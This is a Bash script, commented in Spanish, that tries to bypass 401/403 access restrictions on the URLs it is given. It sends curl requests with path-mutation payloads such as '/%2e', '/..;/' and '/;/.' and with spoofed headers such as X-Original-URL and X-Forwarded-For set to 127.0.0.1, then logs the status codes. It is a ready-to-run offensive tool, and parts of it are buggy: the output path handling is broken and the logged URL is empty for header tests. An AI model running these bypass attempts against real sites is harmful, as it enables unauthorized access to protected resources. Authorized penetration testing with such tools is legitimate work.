#!/bin/bash

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
RESET='\033[0m'

# uso del script
banner() {
  echo -e "${BLUE}======================================"
  echo -e "    BYPASS 401/403 SCRIPT"
  echo -e "======================================${RESET}"
  echo -e "${YELLOW}Uso: ./403_bypass.sh -file archivo.txt -output resultados.txt o ./403_bypass.sh <URL>${RESET}"
  echo -e "${YELLOW}Flags:${RESET}"
  echo -e "  -file    Archivo con las URLs a probar."
  echo -e "  -output  Archivo donde guardar los resultados."
}

# manejo de excepcion
if [ $# -eq 0 ]; then
  banner
  exit 1
fi

# variables
output="~/home/401-3_bypass/resultados.txt"
urls=()

# directorio de salida si no existe
mkdir -p "$output"

# argumentos
while [[ "$#" -gt 0 ]]; do
  case $1 in
    -file) file="$2"; shift ;;
    -output) output="$2"; shift ;;
    *) urls+=("$1") ;;  # Agregar la URL a la lista
  esac
  shift
done

# manejo de excepcion
if [ -z "$file" ] && [ ${#urls[@]} -eq 0 ]; then
  echo -e "${RED}Error: Debes proporcionar un archivo con URLs utilizando -file o una URL directamente.${RESET}"
  exit 1
fi

# funcion checker
test_bypass() {
  url=$1
  payload=$2
  method=$3
  full_curl_command="curl -k -s -o /dev/null -iL -w \"%{http_code},%{size_download}\""

  if [[ $method == "header" ]]; then
    result=$($full_curl_command "$url" $payload)
    echo -e "${GREEN}-->${RESET} ${url} ${YELLOW}${payload}${RESET} : ${BLUE}${result}${RESET} (${method})"
    echo -e "${YELLOW}Comando: ${RESET}${full_curl_command} ${url} ${payload}"
  else
    # Para métodos que modifican la URL
    full_url="${url}${payload}"
    result=$($full_curl_command "$full_url")
    echo -e "${GREEN}-->${RESET} ${full_url} : ${BLUE}${result}${RESET} (${method})"
    echo -e "${YELLOW}Comando: ${RESET}${full_curl_command} ${full_url}"
  fi
  echo "${full_url} : ${result} (${method})" >> "$output"
}

# Leer URLs del archivo si se proporcionó uno
if [ -n "$file" ]; then
  while IFS= read -r url; do
    urls+=("$url")
  done < "$file"
fi

for url in "${urls[@]}"; do
  echo -e "${YELLOW}Probando técnicas de bypass en ${url}${RESET}"

  # tecnicas
  test_bypass "$url" "" "Normal"
  echo ""  # Espacio entre pruebas
  test_bypass "$url" "/%2e" "Path traversal (%2e)"
  test_bypass "$url" "/." "Adding a dot (/.)"
  test_bypass "$url" "//" "Double slashes"
  test_bypass "$url" "/./" "Dot segments"
  test_bypass "$url" "/..;/" "path traversal two"
  test_bypass "$url" "/%20" "Space (%20)"
  test_bypass "$url" "/%09" "Tab (%09)"
  test_bypass "$url" "/?" "Adding ?"
  test_bypass "$url" "/#" "Adding #"
  test_bypass "$url" ".html" "HTML extension"
  test_bypass "$url" "/.php" "PHP extension"
  test_bypass "$url" ".json" "JSON extension"
  test_bypass "$url" "/*" "Wildcard (*)"
  test_bypass "$url" "/;/." "Semicolon"
  test_bypass "$url" "-H 'X-Original-URL: $url'" "header"
  test_bypass "$url" "-H 'X-Custom-IP-Authorization: 127.0.0.1'" "header"
  test_bypass "$url" "-H 'X-Forwarded-For: http://127.0.0.1'" "header"
  test_bypass "$url" "-H 'X-Forwarded-For: 127.0.0.1:80'" "header"
  test_bypass "$url" "-H 'Content-Length: 0' -X POST" "header"
  test_bypass "$url" "-X TRACE" "header"
  test_bypass "$url" "-H 'X-Forwarded-For: 0.0.0.0'" "header"
done

echo -e "${GREEN}Resultados guardados en ${output}${RESET}"
